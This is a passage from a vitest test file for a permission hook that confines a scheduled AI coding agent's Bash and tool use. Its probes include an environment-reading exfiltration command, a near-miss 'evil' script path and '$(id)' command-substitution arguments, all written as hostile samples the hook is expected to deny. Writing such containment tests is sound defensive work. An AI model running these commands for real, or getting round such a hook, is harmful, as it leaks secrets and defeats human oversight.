    expect(v("cat /proc/self/environ")).toBe("deny");
    // gh pr merge is node-side (runAutoMergeGate), never a prompt verb.
    expect(v("gh pr merge --auto")).toBe("deny");
  });

  // #5199 review — prefix-overmatch exfil close. The allowlist carries the
  // prefix `bash …/worktree-manager.sh`; a bare `startsWith(p)` matcher would
  // let a near-miss extension of that path (a sibling exfil script the model
  // Wrote) prefix-match and ALLOW. A match now requires exact-equal OR a
  // trailing-space separator, so only the real script path (with its `--yes
  // create …` args) ALLOWs; the near-miss forms DENY.
  it("near-miss extensions of an allowlisted script path DENY (separator required)", () => {
    expect(
      v("bash /app/shared/plugins/soleur/skills/git-worktree/scripts/worktree-manager.sh-evil"),
    ).toBe("deny");
    expect(
      v("bash /app/shared/plugins/soleur/skills/git-worktree/scripts/evil.sh"),
    ).toBe("deny");
    // the legitimate space-separated form still ALLOWs.
    expect(
      v("bash /app/shared/plugins/soleur/skills/git-worktree/scripts/worktree-manager.sh --yes create bot-fix-1"),
    ).toBe("allow");
  });
});

// AC2c — the spawn-time self-test converts the probe D-new-1 fail-open (a
// crashed/missing hook) into fail-closed: it THROWS (→ cron aborts) rather than
// letting the cron spawn unprotected. Runs the real hook binary via execFileSync.
//
// #5046 PR-2 (AC-P2.2): the self-test now ALSO gates the Tier-2 relax — Task
// must allow, an unknown tool class must still deny, and the spawn's
// settings.json must register the hook under a `*` matcher (the structural
// precondition for sub-agent hook inheritance). The fixtures below build a
// faithful spawn-shaped workspace (real hook at its clone-relative path +
// buildCronEvalSettings output) because the SUT contract is "spawnCwd is a
// real ephemeral spawn workspace".
describe("runHookSelfTest (AC2c fail-closed + AC-P2.2 relax gate)", () => {
  const HOOK_REL = "apps/web-platform/server/inngest/cron-bash-allowlist-hook.mjs";
  // vitest cwd is apps/web-platform; the real hook lives at server/inngest/.
  const REAL_HOOK = join(process.cwd(), "server/inngest/cron-bash-allowlist-hook.mjs");
  const FRAMING_REL = "apps/web-platform/server/inngest/cron-gh-output-framing-hook.mjs";
  const REAL_FRAMING = join(process.cwd(), "server/inngest/cron-gh-output-framing-hook.mjs");
  const tmpDirs: string[] = [];

  afterEach(() => {
    for (const d of tmpDirs.splice(0)) rmSync(d, { recursive: true, force: true });
  });

  /** Build a spawn-shaped workspace: hook source at its clone-relative path,
   *  .claude/cron-allow.txt, and .claude/settings.json. `hookSource` defaults
   *  to the real hook file; `settings` defaults to buildCronEvalSettings. */
  function makeSpawnCwd(opts: {
    hookSource?: string;
    settings?: Record<string, unknown>;
    allow?: string[];
    /** #11076 — the framing hook source; defaults to the real file, `null` omits it. */
    framingSource?: string | null;
    /** #11076 — build the default settings with the framing option on. */
    frameGhOutput?: boolean;
  } = {}): string {
    const spawnCwd = mkdtempSync(join(tmpdir(), "soleur-selftest-"));
    tmpDirs.push(spawnCwd);
    mkdirSync(join(spawnCwd, "apps/web-platform/server/inngest"), { recursive: true });
    writeFileSync(
      join(spawnCwd, HOOK_REL),
      opts.hookSource ?? readFileSync(REAL_HOOK, "utf-8"),
      "utf-8",
    );
    if (opts.framingSource !== null) {
      writeFileSync(join(spawnCwd, FRAMING_REL), opts.framingSource ?? readFileSync(REAL_FRAMING, "utf-8"), "utf-8");
    }
    mkdirSync(join(spawnCwd, ".claude"), { recursive: true });
    const allow = opts.allow ?? [];
    writeFileSync(
      join(spawnCwd, ".claude/cron-allow.txt"),
      allow.length ? allow.join("\n") + "\n" : "",
      "utf-8",
    );
    writeFileSync(
      join(spawnCwd, ".claude/settings.json"),
      JSON.stringify(opts.settings ?? buildCronEvalSettings(spawnCwd, { frameGhOutput: opts.frameGhOutput }), null, 2) + "\n",
      "utf-8",
    );
    return spawnCwd;
  }

  /** A stub hook whose decide path is a fixed per-tool verdict map. */
  function stubHook(verdicts: Record<string, "allow" | "deny">, fallback: "allow" | "deny"): string {
    return [
      "#!/usr/bin/env node",
      'import { readFileSync } from "node:fs";',
      `const verdicts = ${JSON.stringify(verdicts)};`,
      `const fallback = ${JSON.stringify(fallback)};`,
      'const input = JSON.parse(readFileSync(0, "utf-8"));',
      "const v = verdicts[input.tool_name] ?? fallback;",
      "process.stdout.write(JSON.stringify({ hookSpecificOutput: { hookEventName: \"PreToolUse\", permissionDecision: v } }));",
      "process.exit(0);",
    ].join("\n");
  }

  it("throws when the hook is unreachable (would otherwise fail-open)", () => {
    expect(() =>
      runHookSelfTest({
        spawnCwd: "/tmp/soleur-no-such-spawn-cwd-xyz",
        cronName: "cron-x",
        allow: [],
      }),
    ).toThrow(/self-test FAILED/);
  });

  it("passes against a faithful spawn workspace (real hook + `*`-matcher settings)", () => {
    const spawnCwd = makeSpawnCwd();
    expect(() =>
      runHookSelfTest({ spawnCwd, cronName: "cron-x", allow: [] }),
    ).not.toThrow();
  });

  // AC8 test-design M8/M8b — the delivery cross-check is exact: missing, one extra entry, or a reordered list.
  it.each([
    ["missing", (_l: string[]): string[] | undefined => undefined],
    ["one extra entry", (l: string[]): string[] | undefined => [...l, "/tmp/extra/**"]],
    ["reversed", (l: string[]): string[] | undefined => [...l].reverse()],
  ])("throws when settings.json's claudeMdExcludes is %s", (_what, edit) => {
    const spawnCwd = makeSpawnCwd();
    const next = { ...(buildCronEvalSettings(spawnCwd) as Record<string, unknown>) };
    const edited = edit(next.claudeMdExcludes as string[]);
    if (edited === undefined) delete next.claudeMdExcludes;
    else next.claudeMdExcludes = edited;
    writeFileSync(join(spawnCwd, ".claude/settings.json"), JSON.stringify(next, null, 2) + "\n", "utf-8");
    expect(() => runHookSelfTest({ spawnCwd, cronName: "cron-x", allow: [] })).toThrow(/claudeMdExcludes/);
  });

  // AC8 test-design M10/M10b — the self-test probes the write root the hook derives in the clone.
  it("throws when the hook's write root is wider than the clone (a deeper hookSpawnCwd walk)", () => {
    const wider = readFileSync(REAL_HOOK, "utf-8").replace('"../../../.."', '"../../../../.."');
    expect(wider).not.toBe(readFileSync(REAL_HOOK, "utf-8"));
    const spawnCwd = makeSpawnCwd({ hookSource: wider });
    expect(() => runHookSelfTest({ spawnCwd, cronName: "cron-x", allow: [] })).toThrow(/wider than this clone/);
  });

  it("passes with a non-empty allowlist (first verb allows)", () => {
    const spawnCwd = makeSpawnCwd({ allow: ["gh issue list"] });
    expect(() =>
      runHookSelfTest({ spawnCwd, cronName: "cron-x", allow: ["gh issue list"] }),
    ).not.toThrow();
  });

  it("throws when the delivered hook does NOT allow Task (Tier-2 relax missing)", () => {
    // Deny-all stub: the canonical exfil probe passes (deny), the Task relax
    // probe fails → the self-test must catch a reverted/stale hook.
    const spawnCwd = makeSpawnCwd({ hookSource: stubHook({}, "deny") });
    expect(() =>
      runHookSelfTest({ spawnCwd, cronName: "cron-x", allow: [] }),
    ).toThrow(/Task/);
  });

  it("throws when an unknown tool class is ALLOWED (fail-closed catch-all gone)", () => {
    // Stub: denies Bash (exfil probe passes), allows everything else — the
    // unknown-class probe must catch the lost deny-by-default.
    const spawnCwd = makeSpawnCwd({ hookSource: stubHook({ Bash: "deny" }, "allow") });
    expect(() =>
      runHookSelfTest({ spawnCwd, cronName: "cron-x", allow: [] }),
    ).toThrow(/fail-closed|unknown/i);
  });

  it("throws when settings.json registers the hook under a NARROWED matcher (sub-agent inheritance precondition)", () => {
    const spawnCwd = mkdtempSync(join(tmpdir(), "soleur-selftest-"));
    tmpDirs.push(spawnCwd);
    mkdirSync(join(spawnCwd, "apps/web-platform/server/inngest"), { recursive: true });
    writeFileSync(join(spawnCwd, HOOK_REL), readFileSync(REAL_HOOK, "utf-8"), "utf-8");
    mkdirSync(join(spawnCwd, ".claude"), { recursive: true });
    writeFileSync(join(spawnCwd, ".claude/cron-allow.txt"), "", "utf-8");
    const narrowed = buildCronEvalSettings(spawnCwd) as {
      hooks: { PreToolUse: Array<{ matcher: string }> };
    };
    narrowed.hooks.PreToolUse[0].matcher = "Bash"; // sub-agent classes unhooked
    writeFileSync(
      join(spawnCwd, ".claude/settings.json"),
      JSON.stringify(narrowed, null, 2) + "\n",
      "utf-8",
    );
    expect(() =>
      runHookSelfTest({ spawnCwd, cronName: "cron-x", allow: [] }),
    ).toThrow(/matcher/);
  });

  it("throws when settings.json is missing (registration unverifiable → fail-closed)", () => {
    const spawnCwd = makeSpawnCwd();
    rmSync(join(spawnCwd, ".claude/settings.json"));
    expect(() =>
      runHookSelfTest({ spawnCwd, cronName: "cron-x", allow: [] }),
    ).toThrow(/matcher|settings/);
  });

  it("throws when settings.json is MALFORMED (parse failure → fail-closed)", () => {
    const spawnCwd = makeSpawnCwd();
    writeFileSync(join(spawnCwd, ".claude/settings.json"), "{not json", "utf-8");
    expect(() =>
      runHookSelfTest({ spawnCwd, cronName: "cron-x", allow: [] }),
    ).toThrow(/matcher/);
  });

  it("throws when the delivered hook does NOT allow Skill (probed separately from Task)", () => {
    // A clone carrying a Task-only intermediate hook would otherwise
    // fail-close every Skill-invoking cron with the Task probe green.
    const spawnCwd = makeSpawnCwd({
      hookSource: stubHook({ Task: "allow" }, "deny"),
    });
    expect(() =>
      runHookSelfTest({ spawnCwd, cronName: "cron-x", allow: [] }),
    ).toThrow(/Skill/);
  });

  // --- #5199: mcp__playwright__* relaxation self-test probes ---
  it("passes for an ux-audit-shaped workspace (mcp-allow + navigate-origin delivered)", () => {
    const fileLines = [
      ...ISSUE_CREATOR_BASH_ALLOWLIST,
      "mcp-allow mcp__playwright__browser_navigate",
      "mcp-allow mcp__playwright__browser_take_screenshot",
      "navigate-origin https://app.soleur.ai",
    ];
    const spawnCwd = makeSpawnCwd({ allow: fileLines });
    expect(() =>
      runHookSelfTest({
        spawnCwd,
        cronName: "cron-ux-audit",
        allow: ISSUE_CREATOR_BASH_ALLOWLIST,
        mcpAllow: [
          "mcp__playwright__browser_navigate",
          "mcp__playwright__browser_take_screenshot",
        ],
        navigateOrigin: "https://app.soleur.ai",
      }),
    ).not.toThrow();
  });

  it("throws when mcp policy is expected but the file did NOT deliver the directives (delivery cross-check)", () => {
    // File carries bash prefixes only — no mcp-allow/navigate-origin lines — so
    // the hook denies the app-origin navigate the self-test expects to allow.
    const spawnCwd = makeSpawnCwd({ allow: ISSUE_CREATOR_BASH_ALLOWLIST });
    expect(() =>
      runHookSelfTest({
        spawnCwd,
        cronName: "cron-ux-audit",
        allow: ISSUE_CREATOR_BASH_ALLOWLIST,
        mcpAllow: ["mcp__playwright__browser_navigate"],
        navigateOrigin: "https://app.soleur.ai",
      }),
    ).toThrow(/navigate|mcp/i);
  });

  it("throws when a no-mcp cron's hook ALLOWS WebFetch (egress probe added #5199)", () => {
    // Stub: denies Bash (exfil probe passes) + the unknown-class probe, allows
    // Task/Skill, but allows WebFetch — the new egress probe must catch it.
    const spawnCwd = makeSpawnCwd({
      hookSource: stubHook(
        { Bash: "deny", Task: "allow", Skill: "allow", Tier2FailClosedProbeTool: "deny" },
        "allow",
      ),
    });
    expect(() =>
      runHookSelfTest({ spawnCwd, cronName: "cron-x", allow: [] }),
    ).toThrow(/WebFetch|egress|navigate|fail-closed|unknown/i);
  });

// --- #8076: the run-report directive (exit 0) — delivery + self-test probes ---
describe("run-report directive (#8076)", () => {
  it("CRON_RUN_REPORT_LABELS is derived from the leaf: nine agent-filed crons, seo-aeo-audit → its slug, ux-audit AND the handler-filed community-monitor absent (#7122)", () => {
    expect(Object.keys(CRON_RUN_REPORT_LABELS).length).toBe(9);
    expect(CRON_RUN_REPORT_LABELS["cron-seo-aeo-audit"]).toBe("scheduled-seo-aeo-audit");
    expect(CRON_RUN_REPORT_LABELS["cron-legal-audit"]).toBe("scheduled-legal-audit");
    expect(CRON_RUN_REPORT_LABELS["cron-ux-audit"]).toBeUndefined();
    // The handler files this cron's issue; a directive here would make
    // runHookSelfTest probe a filing the agent must not be able to make.
    expect(CRON_RUN_REPORT_LABELS["cron-community-monitor"]).toBeUndefined();
  });

  it("buildAllowlistLines writes `run-report-label <label>` for a mapped cron and never for ux-audit (AC3)", () => {
    const cm = buildAllowlistLines("cron-seo-aeo-audit", ISSUE_CREATOR_BASH_ALLOWLIST, {});
    expect(cm.lines).toContain("run-report-label scheduled-seo-aeo-audit");
    expect(cm.runReportLabel).toBe("scheduled-seo-aeo-audit");
    // Directives are appended AFTER the bash prefixes and never replace one.
    for (const p of ISSUE_CREATOR_BASH_ALLOWLIST) expect(cm.lines).toContain(p);

    const ux = buildAllowlistLines(
      "cron-ux-audit",
      ISSUE_CREATOR_BASH_ALLOWLIST,
      { NEXT_PUBLIC_APP_URL: "https://app.soleur.ai" },
    );
    expect(ux.lines.some((l) => l.startsWith("run-report-label"))).toBe(false);
    expect(ux.runReportLabel).toBeNull();
    // The existing mcp directives still ride the same builder.
    expect(ux.lines).toContain("navigate-origin https://app.soleur.ai");
  });

  it("self-test passes when the file delivered the directive (probe a allows, b/c deny)", () => {
    const fileLines = [
      ...ISSUE_CREATOR_BASH_ALLOWLIST,
      "run-report-label scheduled-seo-aeo-audit",
    ];
    const spawnCwd = makeSpawnCwd({ allow: fileLines });
    expect(() =>
      runHookSelfTest({
        spawnCwd,
        cronName: "cron-seo-aeo-audit",
        allow: ISSUE_CREATOR_BASH_ALLOWLIST,
        runReportLabel: "scheduled-seo-aeo-audit",
      }),
    ).not.toThrow();
  });

  it("self-test throws when the directive is expected but the file did NOT deliver it (delivery cross-check, Guard 1 #1)", () => {
    const spawnCwd = makeSpawnCwd({ allow: ISSUE_CREATOR_BASH_ALLOWLIST });
    expect(() =>
      runHookSelfTest({
        spawnCwd,
        cronName: "cron-seo-aeo-audit",
        allow: ISSUE_CREATOR_BASH_ALLOWLIST,
        runReportLabel: "scheduled-seo-aeo-audit",
      }),
    ).toThrow(/run-report/);
  });

  it("self-test throws when the hook opens exit 0 on a prose mention or a suffixed label (Guard 1 #2/#3)", () => {
    // A hook that matches the label ANYWHERE in the raw command (the bare-token
    // class) allows the prose-mention probe (b) and the suffix probe (c); it
    // still denies the canonical exfil payload, so only the run-report probes
    // can catch it.
    const rawMatchHook = [
      "#!/usr/bin/env node",
      'import { readFileSync } from "node:fs";',
      'const input = JSON.parse(readFileSync(0, "utf-8"));',
      "let v = \"deny\";",
      'if (input.tool_name === "Bash") {',
      '  const c = String(input.tool_input?.command ?? "");',
      '  if (/\\/proc\\//.test(c)) v = "deny";',
      '  else if (c.startsWith("gh issue create")) v = c.includes("scheduled-seo-aeo-audit") ? "allow" : "deny";',
      '  else v = "allow";',
      '} else if (input.tool_name === "Task" || input.tool_name === "Skill") v = "allow";',
      "process.stdout.write(JSON.stringify({ hookSpecificOutput: { hookEventName: \"PreToolUse\", permissionDecision: v } }));",
      "process.exit(0);",
    ].join("\n");
    const spawnCwd = makeSpawnCwd({
      allow: [...ISSUE_CREATOR_BASH_ALLOWLIST, "run-report-label scheduled-seo-aeo-audit"],
      hookSource: rawMatchHook,
    });
    expect(() =>
      runHookSelfTest({
        spawnCwd,
        cronName: "cron-seo-aeo-audit",
        allow: ISSUE_CREATOR_BASH_ALLOWLIST,
        runReportLabel: "scheduled-seo-aeo-audit",
      }),
    ).toThrow(/run-report/);
  });

  // One fake hook failing (b) AND (c) together leaves each probe individually
  // deletable (#8074 review, test-design seat). Three hooks, each regressing
  // exactly ONE probe, pin each probe on its own.
  const oneRegressionHook = (createVerdictJs: string) =>
    [
      "#!/usr/bin/env node",
      'import { readFileSync } from "node:fs";',
      'const input = JSON.parse(readFileSync(0, "utf-8"));',
      "let v = \"deny\";",
      'if (input.tool_name === "Bash") {',
      '  const c = String(input.tool_input?.command ?? "");',
      '  if (/\\/proc\\//.test(c)) v = "deny";',
      `  else if (c.startsWith("gh issue create")) v = (${createVerdictJs}) ? "allow" : "deny";`,
      '  else v = "allow";',
      '} else if (input.tool_name === "Task" || input.tool_name === "Skill") v = "allow";',
      "process.stdout.write(JSON.stringify({ hookSpecificOutput: { hookEventName: \"PreToolUse\", permissionDecision: v } }));",
      "process.exit(0);",
    ].join("\n");
  const LABEL = "scheduled-seo-aeo-audit";
  const selfTestWith = (hookSource: string) => () =>
    runHookSelfTest({
      spawnCwd: makeSpawnCwd({
        allow: [...ISSUE_CREATOR_BASH_ALLOWLIST, `run-report-label ${LABEL}`],
        hookSource,
      }),
      cronName: "cron-seo-aeo-audit",
      allow: ISSUE_CREATOR_BASH_ALLOWLIST,
      runReportLabel: LABEL,
    });

  it("probe (b) alone: a hook that matches the label as a substring but refuses a suffix is caught by the prose-mention probe", () => {
    // Allows `--label <L>` and the prose `--body 'run-report-label <L>'`; denies `<L>x` and `$`.
    const hook = oneRegressionHook(`c.includes("${LABEL}") && !c.includes("${LABEL}x") && !c.includes("$")`);
    expect(selfTestWith(hook)).toThrow(/named in prose/);
  });

  it("probe (c) alone: a hook that matches `--label <L>` as a prefix is caught by the suffix probe", () => {
    // Allows `--label <L>` and `--label <L>x`; denies the prose mention and `$`.
    const hook = oneRegressionHook(`c.includes("--label ${LABEL}") && !c.includes("$")`);
    expect(selfTestWith(hook)).toThrow(/suffixed/);
  });

  it("probe (d) alone: a hook with an exact label token but no $VAR deny is caught by the secret-egress probe", () => {
    const hook = oneRegressionHook(`c.split(/\\s+/).some((t, i, a) => t === "--label" && a[i + 1] === "${LABEL}")`);
    expect(selfTestWith(hook)).toThrow(/\$VAR expansion/);
  });

  it("the real hook passes all four probes for a mapped cron", () => {
    expect(selfTestWith(readFileSync(REAL_HOOK, "utf-8"))).not.toThrow();
  });
});

// #7122 — the `no-file-tools` directive: delivery cross-check + deny probes. A
// cron carrying it must NOT be able to Write/Grep/Task/Skill; the Tier-2 relax
// probes above (Task and Skill must ALLOW) are replaced for it by deny probes.
describe("no-file-tools directive (#7122)", () => {
  const COMMUNITY = "cron-community-monitor";
  const communityLines = () => buildAllowlistLines(COMMUNITY, CRON_BASH_ALLOWLISTS[COMMUNITY], {}, PROD_ROOT);
  const COMMUNITY_VERBS = withRoot(COMMUNITY_ROUTER_READ_VERBS);

  it("buildAllowlistLines emits `no-file-tools` for exactly the CRON_NO_FILE_TOOLS crons, after the bash prefixes, and never a run-report-label for the handler-filed cron", () => {
    expect(CRON_NO_FILE_TOOLS).toEqual([COMMUNITY]);
    const cm = communityLines();
    expect(cm.noFileTools).toBe(true);
    expect(cm.lines).toContain("no-file-tools");
    expect(cm.lines.slice(0, COMMUNITY_ROUTER_READ_VERBS.length)).toEqual(COMMUNITY_VERBS);
    expect(cm.runReportLabel).toBeNull();
    expect(cm.lines.some((l) => l.startsWith("run-report-label"))).toBe(false);
    for (const cron of Object.keys(CRON_BASH_ALLOWLISTS).filter((c) => c !== COMMUNITY)) {
      const b = buildAllowlistLines(cron, CRON_BASH_ALLOWLISTS[cron], { NEXT_PUBLIC_APP_URL: "https://app.soleur.ai" }, PROD_ROOT);
      expect(b.noFileTools, cron).toBe(false);
      expect(b.lines, cron).not.toContain("no-file-tools");
    }
  });

  // P2-6 — behavioural, not a token anchor: run the REAL setupEphemeralWorkspace for the
  // community cron with a `git` shim on PATH that "clones" a minimal tree whose hook is a
  // stub. If setupEphemeralWorkspace forwards `noFileTools: true` to runHookSelfTest, the
  // stub (which allows Write) aborts the setup with the directive's own message; a
  // mutation that passes `false` (or drops the argument) skips that probe, the stub
  // satisfies every other probe, and setup RESOLVES — which fails this test.
  describe("setupEphemeralWorkspace forwards the directive to the self-test (behavioural)", () => {
    const savedEnv = {
      PATH: process.env.PATH,
      ROOT: process.env.CRON_WORKSPACE_ROOT,
      HOOK: process.env.FAKE_CLONE_HOOK_SRC,
      PLUGIN: process.env.SOLEUR_PLUGIN_PATH,
    };
    afterEach(() => {
      process.env.PATH = savedEnv.PATH;
      if (savedEnv.ROOT === undefined) delete process.env.CRON_WORKSPACE_ROOT;
      else process.env.CRON_WORKSPACE_ROOT = savedEnv.ROOT;
      if (savedEnv.HOOK === undefined) delete process.env.FAKE_CLONE_HOOK_SRC;
      else process.env.FAKE_CLONE_HOOK_SRC = savedEnv.HOOK;
      if (savedEnv.PLUGIN === undefined) delete process.env.SOLEUR_PLUGIN_PATH;
      else process.env.SOLEUR_PLUGIN_PATH = savedEnv.PLUGIN;
      probe.override = null;
    });

    /** PATH shim: `git clone <url> <dest>` lays down the plugin sentinel and copies the hook at FAKE_CLONE_HOOK_SRC. */
    function installGitShim(hookSource: string): string {
      const dir = mkdtempSync(join(tmpdir(), "soleur-git-shim-"));
      tmpDirs.push(dir);
      const hookSrc = join(dir, "hook.mjs");
      writeFileSync(hookSrc, hookSource, "utf-8");
      const shim = join(dir, "git");
      writeFileSync(
        shim,
        [
          "#!/usr/bin/env bash",
          'if [[ "$1" == "clone" ]]; then',
          '  dest="${@: -1}"',
          '  mkdir -p "$dest/plugins/soleur/.claude-plugin" "$dest/apps/web-platform/server/inngest"',
          '  : > "$dest/plugins/soleur/.claude-plugin/plugin.json"',
          '  cp "$FAKE_CLONE_HOOK_SRC" "$dest/apps/web-platform/server/inngest/cron-bash-allowlist-hook.mjs"',
          "  exit 0",
          "fi",
          "exit 0",
          "",
        ].join("\n"),
        { mode: 0o755 },
      );
      process.env.FAKE_CLONE_HOOK_SRC = hookSrc;
      process.env.CRON_WORKSPACE_ROOT = dir;
      // #12824 — the community cron's allowlist names <plugin-root>, so setup resolves the read-only root.
      const plugin = join(dir, "plugin");
      mkdirSync(join(plugin, ".claude-plugin"), { recursive: true });
      mkdirSync(join(plugin, "hooks"));
      writeFileSync(join(plugin, ".claude-plugin", "plugin.json"), "{}\n");
      writeFileSync(join(plugin, ".seed-complete"), "seeded tag=t\n");
      process.env.SOLEUR_PLUGIN_PATH = plugin;
      probe.override = () => ({ writable: false, code: "EROFS" });
      process.env.PATH = `${dir}:${savedEnv.PATH}`;
      return dir;
    }

    // Denies the canonical exfil (/proc/…) and the unknown/egress classes, ALLOWS every
    // file tool and every other Bash command: the only probe that can catch it is the
    // no-file-tools Write probe (and, for P2-4, the hostile-argument probe).
    const permissiveStub = String.raw`#!/usr/bin/env node
import { readFileSync } from "node:fs";
const input = JSON.parse(readFileSync(0, "utf-8"));
let v = "deny";
if (input.tool_name === "Bash") {
  v = /\/proc\//.test(String(input.tool_input?.command ?? "")) ? "deny" : "allow";
} else if (["Grep", "Task", "Skill"].includes(input.tool_name)) {
  v = "allow";
} else if (input.tool_name === "Write") {
  // #12824 — allows a Write into the clone only, so it passes the write-root self-test probe.
  v = String(input.tool_input?.file_path ?? "").includes("knowledge-base/") ? "allow" : "deny";
}
process.stdout.write(JSON.stringify({ hookSpecificOutput: { hookEventName: "PreToolUse", permissionDecision: v } }));
process.exit(0);
`;

    it("the community cron: a hook that allows Write aborts setup with the no-file-tools message", async () => {
      installGitShim(permissiveStub);
      await expect(
        setupEphemeralWorkspace({ installationToken: "ghs_FAKEtoken0123456789ABCDEFghijklmnop", cronName: COMMUNITY }),
      ).rejects.toThrow(/no-file-tools.*Write|Write.*no-file-tools/s);
    });

    it("control: the same permissive stub passes setup for a cron WITHOUT the directive (so the rejection above is the forwarded flag, not the stub)", async () => {
      installGitShim(permissiveStub);
      const { ephemeralRoot } = await setupEphemeralWorkspace({
        installationToken: "ghs_FAKEtoken0123456789ABCDEFghijklmnop",
        cronName: "cron-no-directive-control",
      });
      expect(typeof ephemeralRoot).toBe("string");
    });

    it("the community cron passes setup against the REAL hook (directive delivered and honoured end to end)", async () => {
      installGitShim(readFileSync(join(process.cwd(), "server/inngest/cron-bash-allowlist-hook.mjs"), "utf-8"));
      const { spawnCwd } = await setupEphemeralWorkspace({
        installationToken: "ghs_FAKEtoken0123456789ABCDEFghijklmnop",
        cronName: COMMUNITY,
      });
      expect(readFileSync(join(spawnCwd, ".claude/cron-allow.txt"), "utf-8")).toContain("no-file-tools");
    });

    // #11076 (CTO D2) — pins the file the CLI actually reads: the production path writes
    // settings.json with no PostToolUse key, so the framing hook is registered nowhere.
    it("the production setup path writes a settings.json with no PostToolUse key (framing hook dark)", async () => {
      installGitShim(readFileSync(join(process.cwd(), "server/inngest/cron-bash-allowlist-hook.mjs"), "utf-8"));
      const { spawnCwd } = await setupEphemeralWorkspace({
        installationToken: "ghs_FAKEtoken0123456789ABCDEFghijklmnop",
        cronName: "cron-roadmap-review",
      });
      const written = JSON.parse(readFileSync(join(spawnCwd, ".claude/settings.json"), "utf-8"));
      expect(Object.keys(written.hooks)).toEqual(["PreToolUse"]);
      expect(Object.hasOwn(written.hooks, "PostToolUse")).toBe(false);
    });
  });

  // P2-4 — an allowlisted verb with a HOSTILE trailing argument is the real residual
  // surface. The self-test now probes it for a no-file-tools cron and aborts the spawn
  // if the delivered hook ALLOWS it.
  it("P2-4: throws when the delivered hook allows an allowlisted verb with a hostile trailing argument (the stub allows everything but the exfil probe and the file tools)", () => {
    const stub = String.raw`#!/usr/bin/env node
import { readFileSync } from "node:fs";
const input = JSON.parse(readFileSync(0, "utf-8"));
let v = "deny";
if (input.tool_name === "Bash") {
  v = /\/proc\//.test(String(input.tool_input?.command ?? "")) ? "deny" : "allow";
}
process.stdout.write(JSON.stringify({ hookSpecificOutput: { hookEventName: "PreToolUse", permissionDecision: v } }));
process.exit(0);
`;
    const spawnCwd = makeSpawnCwd({ hookSource: stub });
    expect(() =>
      runHookSelfTest({ spawnCwd, cronName: COMMUNITY, allow: COMMUNITY_VERBS, noFileTools: true }),
    ).toThrow(/hostile or altered variant/);
  });

  it("P2-4: the hostile probes cover discord messages and hn mentions, and do NOT run for a cron without the directive", () => {
    const seen: string[] = [];
    const recorder = String.raw`#!/usr/bin/env node
import { readFileSync, appendFileSync } from "node:fs";
const input = JSON.parse(readFileSync(0, "utf-8"));
const c = String(input.tool_input?.command ?? "");
if (input.tool_name === "Bash") appendFileSync(process.env.PROBE_LOG, c + "\n");
const v = input.tool_name === "Bash" && !/\/proc\/|\$\(/.test(c) ? "allow" : "deny";
process.stdout.write(JSON.stringify({ hookSpecificOutput: { hookEventName: "PreToolUse", permissionDecision: v } }));
process.exit(0);
`;
    const log = join(mkdtempSync(join(tmpdir(), "soleur-probe-log-")), "log.txt");
    tmpDirs.push(join(log, ".."));
    process.env.PROBE_LOG = log;
    try {
      const spawnCwd = makeSpawnCwd({ hookSource: recorder });
      // Everything but the file tools denied by the recorder -> the no-file-tools Write probe passes; Bash allow[0] allows.
      runHookSelfTest({ spawnCwd, cronName: COMMUNITY, allow: COMMUNITY_VERBS, noFileTools: true });
      seen.push(...readFileSync(log, "utf-8").split("\n").filter(Boolean));
      expect(seen.some((c) => /discord messages 'HOME\[\$\(id\)\]'/.test(c)), seen.join("|")).toBe(true);
      expect(seen.some((c) => /hn mentions --query 'x\$\(id\)'/.test(c)), seen.join("|")).toBe(true);
      writeFileSync(log, "");
      // No directive: the probes are not run (no `$(id)` command is ever sent).
      runHookSelfTest({ spawnCwd, cronName: COMMUNITY, allow: COMMUNITY_VERBS });
    } catch (e) {
      // The second call may legitimately throw on the Tier-2 probes of the recorder; only the log matters.
      if (!/self-test FAILED/.test(String(e))) throw e;
    } finally {
      delete process.env.PROBE_LOG;
    }
    expect(readFileSync(log, "utf-8")).not.toContain("$(id)");
  });

  it("passes against the real hook when the file delivered the directive (Write/Grep/Task/Skill all deny; the Task-allow relax probe is not run)", () => {
    const c = communityLines();
    const spawnCwd = makeSpawnCwd({ allow: c.lines });
    expect(() =>
      runHookSelfTest({
        spawnCwd,
        cronName: COMMUNITY,
        allow: COMMUNITY_VERBS,
        runReportLabel: c.runReportLabel,
        noFileTools: c.noFileTools,
      }),
    ).not.toThrow();
  });

  it("#12824 Guard 2 row 9: the self-test fed the RAW <plugin-root> lines (unsubstituted) aborts", () => {
    const c = communityLines();
    const spawnCwd = makeSpawnCwd({ allow: c.lines });
    expect(() =>
      runHookSelfTest({ spawnCwd, cronName: COMMUNITY, allow: [...COMMUNITY_ROUTER_READ_VERBS], noFileTools: true }),
    ).toThrow(/self-test FAILED/);
  });

  it("throws when the directive is expected but the file did NOT deliver it (delivery cross-check)", () => {
    const spawnCwd = makeSpawnCwd({ allow: COMMUNITY_VERBS });
    expect(() =>
      runHookSelfTest({ spawnCwd, cronName: COMMUNITY, allow: COMMUNITY_VERBS, noFileTools: true }),
    ).toThrow(/no-file-tools/);
  });

  it("throws when the delivered hook ALLOWS Write — a hook stub that allows Write aborts the spawn", () => {
    // Denies the exfil probe; allows Write. Every other tool denies.
    const spawnCwd = makeSpawnCwd({ hookSource: stubHook({ Bash: "deny", Write: "allow" }, "deny") });
    expect(() => runHookSelfTest({ spawnCwd, cronName: COMMUNITY, allow: [], noFileTools: true })).toThrow(/no-file-tools.*Write|Write.*no-file-tools/s);
  });

  it("each deny probe stands alone: a stub that allows only Grep / Task / Skill is caught by that tool's probe", () => {
    for (const tool of ["Grep", "Task", "Skill"]) {
      const spawnCwd = makeSpawnCwd({ hookSource: stubHook({ Bash: "deny", [tool]: "allow" }, "deny") });
      expect(
        () => runHookSelfTest({ spawnCwd, cronName: COMMUNITY, allow: [], noFileTools: true }),
        tool,
      ).toThrow(new RegExp(`no-file-tools[^]*${tool}`));
    }
  });

  it("without the flag the Tier-2 relax is unchanged (Task/Skill still must allow)", () => {
    const spawnCwd = makeSpawnCwd({ hookSource: stubHook({ Bash: "deny", Write: "allow" }, "deny") });
    expect(() => runHookSelfTest({ spawnCwd, cronName: "cron-x", allow: [] })).toThrow(/Task/);
  });
});

  // #11076 — the gh-output framing self-test (Guard 3). Every case uses the REAL containment
  // hook: a stubbed containment file would run inside the framing hook's dynamic import.
  describe("runFramingHookSelfTest (#11076)", () => {
    const NODE = resolveNodeBin();
    const FRAMED_JSON = JSON.stringify({
      hookSpecificOutput: { hookEventName: "PostToolUse", additionalContext: UNTRUSTED_PREAMBLES.github },
    });
    const framingStub = (body: string): string =>
      ['import { readFileSync } from "node:fs";', 'const input = JSON.parse(readFileSync(0, "utf-8"));', body, "process.exit(0);"].join("\n");
